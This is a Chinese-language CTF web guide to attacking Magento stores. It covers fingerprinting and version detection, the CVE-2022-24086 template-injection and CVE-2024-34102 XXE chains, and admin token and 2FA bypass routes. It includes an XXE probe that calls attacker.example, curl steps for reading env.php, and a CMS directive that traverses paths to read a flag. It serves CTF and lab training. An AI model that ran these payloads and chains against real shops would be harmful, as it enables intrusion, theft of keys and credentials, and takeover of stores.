---
title: "CTF Web - Magento 电商漏洞面"
categories: ["web"]
topics:
  - "模块路由（frontName）与控制器约定"
  - "版本判定与指纹"
  - "CVE-2022-24086 邮件模板注入"
  - "CVE-2024-34102 XXE 与 crypt key 链"
  - "CMS 模板指令与后台 2FA"
  - "REST/GraphQL 与搜索条件注入"
signals:
  - "Set-Cookie 含 private_content_version 或 form_key"
  - "响应头出现 X-Magento-Tags 或 X-Magento-Cache-Debug"
  - "静态资源路径形如 /static/version1712345678/frontend/Magento/luma/en_US/"
  - "/rest/V1/store/storeConfigs 返回 JSON 配置"
  - "/downloader/ 返回 Magento Connect Manager 登录页"
  - "/magento_version 返回 Magento/1.9.x"
  - "/admin 302 到 /admin/admin/index/index 或自定义后台路径"
  - "页面 HTML 含 data-mage-init 与 mage/cookies 脚本"
load_when: "目标出现上述信号、需要判断利用路线时加载本文"
---

# CTF Web - Magento 电商漏洞面

> **适用版本**：Magento Open Source 2.4.4–2.4.7（含 p1–p9 补丁）、Adobe Commerce 2.4.x、Magento 1.9.x（2020-06 已 EOL）
> **最后更新**：2026-12-13
> **覆盖**：模块路由与指纹、版本判定、邮件模板注入、XXE/CosmicSting 链、CMS 模板指令、后台与 REST 面
> **参考**：Adobe Commerce 开发者文档、magento/magento2 仓库、NVD 条目

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

- 响应头 `Set-Cookie: private_content_version=...` 且同时有 `form_key=...` → 几乎可以断定是 Magento 2，这两个 Cookie 是页面缓存与表单 CSRF 的固定组合。
- 响应头出现 `X-Magento-Tags`、`X-Magento-Vary`、`X-Magento-Cache-Debug: 1` → 走了 Magento 的 PageCache/Varnish 集成，`Cache-Debug: 1` 说明 `MAGE_MODE=developer`。
- 静态资源 URL 形如 `/static/version1712345678/frontend/Magento/luma/en_US/Magento_Theme/js/...` → Magento 2 的静态部署版本号，`version` 后 10 位是部署时间戳。
- 页面 `<script type="text/x-magento-init">` 或 `data-mage-init='{"...":{}}'` → Magento 2 的 JS 初始化约定，Magento 1 不会有。
- `/downloader/` 返回 "Magento Connect Manager" 登录页，或 `/js/mage/`、`/skin/frontend/` 存在 → Magento 1.x（已 EOL，绝大多数已知漏洞无补丁）。
- `/magento_version` 返回 `Magento/1.9.4.5` 一类纯文本 → Magento 1 的版本泄露端点，直接给出精确版本。
- `/admin` 302 到 `/admin/admin/index/index`，或访问 `/admin` 返回带 `adminhtml` 字样的登录页 → 后台入口；若 404 则后台被改了 `frontName`（见下节 `env.php`）。
- `/rest/V1/store/storeConfigs`、`/rest/V1/directory/countries` 匿名返回 JSON → REST API 开启且未强制鉴权，是 Magento 2 最好用的指纹。
- `/graphql` 对 `{storeConfig{store_code}}` 返回 JSON → Magento 2.3+ 的 GraphQL 面开启，可按 schema 枚举。
- 访问不存在的路径返回带 `Magento` 字样的 404 页，或 `/pub/errors/` 可列目录 → 错误页模板落在 webroot，说明部署不规范。
- `composer.json`、`composer.lock`、`.git/config`、`app/etc/env.php` 任一可直接 GET → 源码/配置泄露，直接跳到 crypt key 与 DB 凭据。
- `/setup/` 返回安装向导而非 302 → 安装目录未删；多数情况下会提示"已安装"，但错误信息仍泄露路径与版本。
- 商品页 URL 带 `?___store=default&___from_store=...` → Magento 的多店铺切换参数，可用于改 `store` 上下文绕过按店配置的规则。

**看到 X → 下一步做什么**

- 确认是 Magento 2 后先抓 `/rest/V1/store/storeConfigs`：返回体里的 `base_url`、`code`、`locale` 能确认站点根与店铺数，遇到多店铺要按 `store` 分别测。
- 拿到 `env.php` 或 `crypt/key` → 直接转向会话/序列化伪造，不必再打前台；`crypt` 的 `key` 是 Magento 加密与签名会话的根。
- 版本落在 2.3.7-p2 / 2.4.3-p1 及更早 → 优先试 CVE-2022-24086 的结账邮件模板链（未授权）。
- 版本落在 2.4.7 及更早且 REST 可用 → 试 CVE-2024-34102 的 XXE（CosmicSting），目标是读 `app/etc/env.php`。
- 后台能打开但登录失败 → 先试 `/rest/V1/integration/admin/token` 拿 bearer token，绕过表单 `form_key` 与 2FA 页面流程。
- 看到 CMS 页面/块的编辑入口（后台）→ 用 `{{config path="..."}}`、`{{block}}` 指令读配置或实例化 block，这是后台到 RCE 的常规路径。
- 前台有评论/地址/结账表单且能触发邮件 → 记录哪些字段会进入邮件模板，模板注入的输入面就在这里。
- 只有静态站表现（无 Cookie、无 REST）→ 先确认是不是被 CDN 缓存挡在前面，用随机 query 与 `Cache-Control: no-cache` 复测源站。

**补测清单（按序执行，命中即止）**

1. `curl -sSI https://TARGET/` 抓 `set-cookie`、`x-magento-*`，确认 Magento 2 还是 1。
2. `curl -sS https://TARGET/rest/V1/store/storeConfigs` 与 `/rest/V1/directory/countries`，确认 REST 与店铺结构。
3. `curl -sS https://TARGET/magento_version`、`/downloader/`、`/js/mage/`，补 Magento 1 判定。
4. `curl -sS https://TARGET/composer.json`、`/composer.lock`、`/app/etc/env.php`、`/.git/config`。
5. `curl -sS -o /dev/null -w '%{http_code}' https://TARGET/setup/`、`/pub/errors/`、`/admin`。
6. 从静态资源 `version` 时间戳与 `composer.lock` 里的 `magento/product-community-edition` 版本交叉确认补丁级别。

## 核心知识点

### 模块、路由与 frontName

- Magento 2 的每个模块在 `app/code/<Vendor>/<Module>/etc/module.xml` 声明，路由在 `etc/frontend/routes.xml`：`<route id="catalog" frontName="catalog">`。
- URL 与路由的映射是 `/<frontName>/<controllerPath>/<actionPath>`，例如 `catalog/product/view` → `Magento\Catalog\Controller\Product\View::execute()`。
- 后台路由固定在 `adminhtml` 区域，`<route id="adminhtml">` 的 frontName 由 `env.php` 的 `backend.frontName` 覆盖（默认 `admin`）。
- `etc/adminhtml/routes.xml` 决定后台控制器；`etc/webapi.xml` 决定 REST 路径与方法，是找未授权接口的第一手资料。
- `etc/di.xml` 里的 `preference` 与 `plugin` 可改写任意类行为，第三方模块常在这里插入未鉴权逻辑。
- 布局文件 `view/frontend/layout/<route>_<controller>_<action>.xml` 决定页面块结构；`cacheable="false"` 的块不参与全页缓存。
- URL 重写落库在 `url_rewrite` 表，`/catalog/product/view/id/<id>` 恒可用（不受 rewrite 影响），是绕过 SEO 路径的稳定入口。
- 控制器返回值类型决定响应：`Page`（HTML）、`Json`（`application/json`）、`Raw`、`Redirect`；`Json` 控制器是 REST 之外最容易被忽略的接口面。
- 多店铺用 `store` 维度隔离配置，`?___store=<code>` 切换上下文；不同 store 的 base URL、支付、邮件模板都可能不同，测漏洞要逐个 store 过。
- 模块启用状态不等于路由可用：`etc/config.xml` 的 `default/<section>` 与后台配置项也会影响功能是否暴露。

### 版本判定与指纹

- Magento 2 的静态资源带 `/static/version<deploy_timestamp>/`，时间戳不等于版本，但能证明是 M2 且知道部署时间。
- `composer.lock` 里的 `magento/product-community-edition` / `magento/product-enterprise-edition` 的 `version` 字段是精确版本（如 `2.4.6-p3`）。
- 辅助判据：`pub/static/deployed_version.txt`、`var/composer_home/`、`app/etc/config.php`（模块列表与版本化配置）。
- `X-Magento-Cache-Debug: 1` 只在 `MAGE_MODE=developer` 或 Varnish 调试开启时出现，说明这是开发/测试环境，错误页更详细。
- Magento 1 的指纹：`/magento_version` 纯文本、`/js/mage/`、`/skin/frontend/<package>/<theme>/`、`Mage_Core` 注释、`/downloader/`。
- Magento 1 的补丁等级看 `app/Mage.php` 的 `getVersion()` 输出与 `Mage_Core_Model_App::VERSION`，或 `app/etc/local.xml` 是否可读。
- 版本到补丁的映射查 Adobe 安全公告（APSB 系列）与 `magento/magento2` 的 release tag；`2.4.7-p*` 的编号越高修补越全。
- 二次确认：`/rest/V1/store/storeConfigs` 的返回字段随版本变化（如 `base_currency_code` 的默认值），可作为低置信度旁证。

| 场景 | 判据 | 动作 |
| --- | --- | --- |
| 只有 Cookie 指纹 | `private_content_version` + `form_key` | 按 M2 处理，抓 REST 与静态 version |
| 静态 version 存在 | `/static/version1712345678/` | 记录部署时间，结合 composer.lock 定版本 |
| 前台全 404 但 Cookie 有 | 站点在维护模式或被 CDN 挡 | 加 `?___store=default` 与随机 query 复测源站 |
| 后台 404 | `backend.frontName` 被改 | 从 `env.php`/报错页/`app/etc/config.php` 找真实 frontName |
| 无 REST 响应 | Web 服务器未转发 `/rest` 或 API 关闭 | 改走 `/index.php/rest/...` 与 GraphQL `/graphql` |

### CVE-2022-24086 邮件模板注入

- 影响 Magento 2.3.7-p2、2.4.3-p1 及更早（Adobe 2022-02 批次补丁修复），性质是"输入校验不足导致未授权远程代码执行"。
- 触发面在结账流程中会被写入邮件模板渲染上下文的数据（公开分析多指认 `estimate-shipping-methods` 的 `address` 字段）；下单/估价触发的确认邮件会用模板过滤器渲染这些值。
- Magento 的模板引擎 `Magento\Framework\Filter\Template` 支持 `{{block class="..." ...}}`、`{{var}}`、`{{config path="..."}}`，`block` 指令会按 `class` 参数实例化对象并调用其方法。
- 因此可控字符串进入模板渲染 = 可控 block 类实例化 = 可调用带副作用的方法；构造到文件写入/命令执行即可 RCE。
- 未授权的原因：`guest-carts` 系列 REST 端点允许匿名创建购物车并提交地址，不需要登录态。
- 补丁做了什么：对进入模板的字段加白名单/转义，禁止 `{{` 指令解析；绕过思路因此转向未被补丁覆盖的字段或第三方模板。
- 实战步骤：`POST /rest/V1/guest-carts` 建车拿 `cartId` → 用该 id 提交估价/地址 → 触发邮件模板 → 观察回连或文件落地。
- 失败常见原因：站点关闭游客结账、邮件异步队列（cron 消费，延迟数分钟）、SMTP 未配置导致模板根本不渲染。
- 与 SSTI 的差别：不是通用模板引擎，只有 `Template` 过滤器处理的字段可注入，判定要看字段是否进入 `email_template` 渲染链。

```bash
# 匿名建车（Magento 2 REST），拿到 cartId 后才能打估价/地址相关端点
curl -sS -X POST 'https://target/rest/V1/guest-carts' -H 'content-type: application/json'
# 用返回的 masked id 提交地址/估价，观察是否进入邮件模板渲染
curl -sS -X POST "https://target/rest/V1/guest-carts/$CART/estimate-shipping-methods" \
  -H 'content-type: application/json' \
  -d '{"address":{"country_id":"US","postcode":"10001","region_id":12}}'
```

### CVE-2024-34102（CosmicSting）XXE 与 crypt key 链

- 影响 Adobe Commerce / Magento 2.4.7 及更早（2.4.7-p1 等补丁批次修复），性质是 XML 外部实体处理不当。
- 入口在 REST 的 XML 请求体解析：`Content-Type: application/xml` 且 body 带 `<!DOCTYPE ... [ <!ENTITY ...> ]>` 时，解析器会去取外部实体。
- 目标文件首选 `app/etc/env.php`：里面的 `crypt.key` 是 Magento 加密/解密与部分签名的根，拿到它就能伪造会话或解密凭据。
- 带外方式：实体指向攻击者 HTTP/DNS，或用参数实体把文件内容拼进错误信息回显；盲 XXE 时用 `php://filter` + 报错。
- 链的后半段：用 `crypt.key` 配合同批次修补的其他问题（会话/反序列化面）完成管理员接管，公开利用把它串成"未授权 → 管理员 → RCE"。
- 前置条件：REST 可达、XML 解析器未禁用实体（PHP 8 下需代码显式关闭实体加载，Magento 的 `DOMDocument` 使用方式决定了是否可利用）。
- 判定可用的最快方式：提交带外部实体的 XML，看自建 listener 是否收到解析器请求；没有回连不代表不可用，可能只是盲 XXE。
- 与 CVE-2022-24086 的区别：前者打模板渲染，后者打 XML 解析；两条链互不依赖，但都建立在"匿名 REST 可达"上。

```xml
<!-- 提交给 XML 解析端点，验证外部实体是否被加载（盲 XXE 探针） -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE r [ <!ENTITY % x SYSTEM "http://attacker.example/probe.dtd"> %x; ]>
<r><address><country_id>US</country_id></address></r>
```

### CMS 模板指令与后台注入面

- 后台 CMS 页面/块的内容支持 `{{block}}`、`{{widget}}`、`{{var}}`、`{{config path="..."}}`、`{{store url="..."}}`、`{{template config_path="..."}}`。
- `{{config path="web/unsecure/base_url"}}` 这类指令能读任意配置项；能编辑 CMS 内容就等于能读 `crypt.key` 之外的多数配置。
- `{{block class="Magento\\Framework\\View\\Element\\Template" ...}}` 可实例化指定类，配合 `template` 参数做路径包含；这是后台到文件读取/代码执行的经典一步。
- `{{template config_path="design/email/header_template"}}` 用于邮件模板复用，邮件模板本身也走同一套过滤器，注入面比 CMS 更隐蔽。
- Widget 指令 `{{widget type="Vendor\\Module\\Block\\Widget\\X" ...}}` 的参数会直接注入到 block 的 setData，找带文件/URL 参数的 widget。
- 后台编辑器通常还有 WYSIWYG，允许原始 HTML；上传的媒体文件放在 `pub/media/`，若是 PHP 可解析的部署就是 webshell。
- 模板指令受 `Magento\Framework\Filter\Template` 的 `$directivePattern` 控制，补丁常在这里加过滤；绕过要盯新允许的指令与新参数。
- 前台可写的 CMS 面：评论、产品评价、客户自定义属性；只要这些内容进入邮件或 CMS 渲染就具备同等能力。
- 后台还提供 "System → Import/Export"、"Cache Management"，导入 CSV 可写任意表，导出可读数据；拿到后台优先看这两处。

### 后台、2FA 与会话

- 后台路径由 `app/etc/env.php` 的 `'backend' => ['frontName' => 'admin']` 决定，改这里即可换路径；找不到 `/admin` 时先读 `env.php`。
- Magento 2.4.0 起后台强制 Two-Factor Auth（`Magento_TwoFactorAuth`），但可通过 `bin/magento module:disable` 或配置关闭，CTF 里常被关。
- 后台会话 Cookie 名是 `admin`（与前台 `PHPSESSID` 分开），`form_key` 仍是所有 POST 的 CSRF 校验字段。
- `/rest/V1/integration/admin/token` 用 `username`/`password` 换 bearer token；历史版本对该端点无速率限制，是后台爆破的旁路。
- token 有效期由 `Magento\Integration\Model\Oauth\Token` 管理，默认长期有效，拿到后可直接调 `admin` 组接口。
- 会话存储：默认 `var/session/sess_<id>` 文件，或 Redis（`session.save_handler`）；文件存储时 LFI 打 session 文件是另一条链。
- 后台登录失败信息与锁定策略：连续失败触发 `admin_user` 的锁定，但 REST token 端点通常不受同一策略约束。
- 管理员密码哈希是 `hash('sha256', salt . password)` 的 Magento 1 风格或 PHP `password_hash`（M2 后期），离线破解看 `admin_user.password` 格式。
- 2FA 的 `Magento_TwoFactorAuth` 允许 "trust this device" Cookie，若密钥固定在配置里可伪造。

### REST/GraphQL 与搜索条件

- 匿名可用的 REST 组：`/rest/V1/guest-carts/*`、`/rest/V1/store/*`、`/rest/V1/directory/*`、`/rest/V1/products`（视权限配置）。
- `GET /rest/V1/products?searchCriteria[pageSize]=100&searchCriteria[filterGroups][0][filters][0][field]=sku` 能批量导出商品；`fields` 参数可裁剪返回体。
- `searchCriteria` 的 `field` 与 `conditionType` 在核心层有白名单，但第三方模块常把 `field` 直接拼进 SQL，形成注入（认证后居多）。
- GraphQL：`/graphql` 支持 `products`、`customer`、`cart`；`customer` 相关 mutation 需要 token，但 `storeConfig` 与 `products` 常匿名可查。
- GraphQL 的 introspection 通常在生产关闭；`__schema` 报错文案能确认版本与模块集合。
- 商品列表的 `sortOrders` 字段同样可能被拼接，测注入时优先试 `sortOrders[0][field]`。
- `estimate-shipping-methods` 与 `totals-information` 接受嵌套对象，是模板注入与反序列化面的常见入口。
- REST 的 XML 支持是 XXE 的前提；`Accept: application/xml` 与 `Content-Type: application/xml` 两条都要试。
- API 鉴权走后，`Authorization: Bearer <token>` 可直接访问 `admin` 组资源；token 泄露常来自 `env.php`、日志、前端误配。

## 攻击链与解题流程

### Step 1

**目的**：确认 Magento 主版本、精确版本与可用攻击面（REST / GraphQL / 后台）。

**命令**：`curl -sSI https://target/ | grep -iE 'set-cookie|x-magento'`；`curl -sS https://target/rest/V1/store/storeConfigs | jq .`；`curl -sS https://target/composer.lock | jq -r '.packages[]|select(.name|test("magento/product"))|.version'`

**失败分支**：`composer.lock` 404 时，用 `/static/version<ts>/` 时间戳 + 已知版本发布时间窗口推断；REST 被关时改 `/index.php/rest/V1/...` 与 `/graphql`。

### Step 2

**目的**：拿到 `app/etc/env.php` 或在读不到的情况下确认 crypt key 是否已泄露（源码包、备份、`.git`）。

**命令**：`curl -sS https://target/app/etc/env.php`、`/app/etc/env.php.bak`、`/.git/index`；配合 `.git` 泄露用 `git-dumper` 拉全量再找 `crypt.key`。

**失败分支**：全部 403 时，转 XXE（Step 3）读文件；若版本已修补 XXE，则转模板注入读 `{{config path="...">}}` 拿不到 key 的部分，改用后台或会话伪造路线。

### Step 3

**目的**：用未授权链拿到代码执行或文件读取——按版本二选一：≤2.4.3-p1 打 CVE-2022-24086，≤2.4.7 打 CVE-2024-34102。

**命令**：先建匿名车 `curl -sS -X POST https://target/rest/V1/guest-carts`，再按链提交 payload；XXE 用 `Content-Type: application/xml` 指向自建 DTD。

**失败分支**：模板链无回显时检查邮件是否异步（等 cron）或 SMTP 未配置；XXE 无回连时改盲 XXE（`php://filter` + 报错）或换 `Accept: application/xml` 的读取端点。

### Step 4

**目的**：把读到的 `crypt.key` / DB 凭据转成管理员会话或后台 token，取得稳定控制。

**命令**：用 key 伪造/解密会话后 `curl -sS -H 'Authorization: Bearer <token>' https://target/rest/V1/customers/search`；或直接 `POST /rest/V1/integration/admin/token` 拿 token。

**失败分支**：token 端点被锁时，改走 `admin` 会话 Cookie + `form_key` 的表单流程；2FA 开着时找 `Magento_TwoFactorAuth` 的 trust cookie 或直接禁用模块的配置写入点。

### Step 5

**目的**：在后台落地持久化（CMS 模板 / 上传 / 导入），读取 flag 或目标数据并验证可复现。

**命令**：后台 CMS 页面写入 `{{block class="Magento\\Framework\\View\\Element\\Template" template="../../../../flag"}}`，或上传媒体文件后访问 `/pub/media/...`。

**失败分支**：模板指令被过滤时改用 `{{config path="..."}}` 读配置、用 Import 写表；仍不行则退回 Step 3 的 XXE 直接读 `/flag`（文件权限允许时最省事）。

## 常见变体与绕过

- **游客车匿名链**：`guest-carts` 允许匿名创建；判据是 `POST /rest/V1/guest-carts` 返回 30+ 字符的 masked id 而非 401。
- **邮件模板注入**：结账字段进入 `Template` 过滤器；判据是提交 `{{var x}}` 后邮件/日志里出现被解析后的值而不是原文。
- **XML 解析 XXE**：REST 接受 `application/xml`；判据是带外部实体的请求让 listener 收到解析器回连，或错误页暴露文件内容片段。
- **CMS 指令注入**：后台 CMS 内容支持 `{{block}}`；判据是保存后前台渲染出 block 输出，而非原样显示指令文本。
- **配置读取型注入**：`{{config path="web/unsecure/base_url"}}`；判据是页面输出与已知配置值一致（可用于确认注入生效）。
- **后台路径隐藏**：`backend.frontName` 被改；判据是 `/admin` 404 但 `env.php` 或 `config.php` 里存在自定义 frontName。
- **REST token 爆破**：`/rest/V1/integration/admin/token` 无速率限制；判据是连续错误请求不返回 429，且响应时间稳定。
- **2FA 绕过**：模块被禁用或 trust cookie 可伪造；判据是登录后直接进 dashboard，不出现 2FA 表单。
- **多店铺串号**：`?___store=` 切换上下文；判据是同一路径不同 store 返回不同 base URL/配置，且缓存未按 store 分离。
- **静态版本号误导**：`/static/version<ts>/` 的时间戳被误当版本；判据是 `composer.lock` 与时间戳推算的版本区间不一致。
- **Magento 1 Connect 后台**：`/downloader/` 可登录；判据是默认凭据进入 "Magento Connect Manager" 并可安装扩展（等于 RCE）。

## 工具与脚本模板

- `whatweb -a 3 https://target`：一次拿到 `Magento`、版本、Cookie 与静态指纹。
- `curl -sSI`：手验 `x-magento-*`、`set-cookie`，比扫描器更可靠。
- `nmap -sV -p 80,443,8080,9200,6379`：顺带确认 Elasticsearch/Redis（Magento 2 的搜索与会话后端）。
- `ffuf -u https://target/FUZZ -w magento.txt`：字典放 `app/etc/env.php`、`composer.lock`、`setup/`、`downloader/`、`pub/errors/`。
- `git-dumper https://target/.git/ out/`：`.git` 泄露时拉全量源码，直接读 `env.php` 与模块代码。
- `nuclei -t http/cves/2022/CVE-2022-24086.yaml`：版本命中后先跑现成模板确认，再手工构造。
- `sqlmap -u 'https://target/rest/V1/products?searchCriteria[...]' --level 5`：只在确认参数拼接后使用，Magento 的 REST 参数结构复杂，先手工定位再交给工具。
- `jq`：REST 返回体嵌套深，`jq '.items[0].sku'` 比肉眼快。
- `magescan`（Sucuri）：Magento 1/2 的版本与配置错误扫描，含 `/downloader/`、`/magento_version` 检查。
- `phpggc`：拿到 `crypt.key` 与反序列化点后生成 PHP gadget 链。
- `interactsh-client`：XXE 与模板注入的带外回连，记录时间戳。
- `bin/magento`（有 shell 时）：`deploy:mode:show`、`module:status`、`cache:flush`，比猜配置快。

```python
# Magento 2 指纹与版本粗判（依赖：requests）
import re, requests
B = "https://target"
s = requests.Session()
r = s.get(B + "/", timeout=10)
ck = ";".join(s.cookies.keys())
print("magento2:", "private_content_version" in ck or "form_key" in ck, ck)
tags = r.headers.get("x-magento-cache-debug"), r.headers.get("x-magento-tags")
print("cache headers:", tags)
m = re.search(r"/static/version(\d+)/", r.text)
print("deploy_ts:", m.group(1) if m else None)
print("rest:", s.get(B + "/rest/V1/store/storeConfigs", timeout=10).status_code)
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| 所有路径都 200 且内容相同 | 全页缓存/CDN 把 404 也缓存了 | 加随机 query、`Cache-Control: no-cache`，或换 `Host` 直连源站 |
| REST 全 404 | Web 服务器未转发 `/rest` 或用了子目录部署 | 试 `/index.php/rest/...`、`/pub/rest/...`、确认 `base_url` 是否带子路径 |
| 模板 payload 提交成功但无反应 | 邮件异步（cron）或 SMTP 未配置，模板未渲染 | 等 1–5 分钟看队列；换触发同步渲染的字段（CMS 页/评论） |
| XXE 无回连 | 解析器禁用了外部实体，或请求体未被 XML 解析 | 换 `Accept: application/xml` 端点、试参数实体与盲 XXE |
| 后台登录一直失败 | `form_key` 缺失、2FA 开启或账号锁定 | 先 GET 登录页取 `form_key`，再走 REST token 端点 |
| 拿到 token 但调接口 403 | token 属于 customer 组而非 admin 组 | 换 `/rest/V1/integration/admin/token`，或用 `acl` 允许的资源路径 |
| 静态 version 时间戳被当作版本 | 时间戳只表示 `static:deploy` 时间 | 以 `composer.lock` 的 `version` 字段为准 |

- 验证：只有 `private_content_version` 与 `/rest/V1/store/storeConfigs` 同时成立，才判定为 Magento 2 而非"长得像的电商站"。
- 验证：版本判定必须有两个独立来源（`composer.lock` + 静态 version 推算），单一指纹只能作为假设。
- 验证：模板注入要看到"指令被解析后的输出"（如 `{{config}}` 变成具体 URL），回显原文说明过滤器没走。
- 验证：XXE 要有解析器侧的可观测证据（listener 请求或错误页含文件片段），仅"请求返回 500"不算。
- 验证：管理员接管要能调用一个 `admin` 组接口并拿到数据，拿到 token 字符串本身不算。
- 验证：RCE/文件读取要落地为可重复命令（`id` 输出或 flag 内容），且第二次执行仍成功。

## 进阶方向

- 在隔离环境复现 CVE-2022-24086 的完整链：匿名建车 → 估价 → 邮件模板渲染，量化 cron 与 SMTP 配置对可利用性的影响。
- 复现 CosmicSting 的 XXE → `env.php` → 会话伪造链，重点记录 PHP 8 下实体加载的开关差异。
- 枚举 `Magento\Framework\Filter\Template` 的指令白名单随版本的变化，找补丁未覆盖的指令参数。
- 对比 Magento 2 REST 与 GraphQL 的鉴权差异：同一资源在两组接口下的 ACL 判定是否一致。
- 研究多店铺（`store` 维度）的缓存键与配置继承，找跨店串号与配置泄露。
- 分析 `crypt.key` 的具体用途（加密、HMAC、cookie 签名），构造最小伪造实验验证其边界。
- 测后台 2FA 的 trust cookie 与模块禁用路径，确认在仅有配置写权限时的绕过成本。
- Magento 1 的 `/downloader/` 与现代 PHP 版本的兼容性，评估老站在新环境下的可利用性。

## 参考来源

- Adobe Commerce 开发者文档（模块/路由/配置）：https://developer.adobe.com/commerce/php/development/ （访问于 2026-12-13）
- Adobe Commerce Web API（REST/GraphQL）文档：https://developer.adobe.com/commerce/webapi/ （访问于 2026-12-13）
- magento/magento2 源码仓库：https://github.com/magento/magento2 （访问于 2026-12-13）
- magento/magento2 版本发布记录：https://github.com/magento/magento2/releases （访问于 2026-12-13）
- NVD：CVE-2022-24086（Commerce 输入校验不足）：https://nvd.nist.gov/vuln/detail/CVE-2022-24086 （访问于 2026-12-13）
- NVD：CVE-2024-34102（Commerce XXE / CosmicSting）：https://nvd.nist.gov/vuln/detail/CVE-2024-34102 （访问于 2026-12-13）
- OWASP XXE 防御速查表：https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html （访问于 2026-12-13）
- PayloadsAllTheThings（模板注入/XXE 载荷集）：https://github.com/swisskyrepo/PayloadsAllTheThings （访问于 2026-12-13）
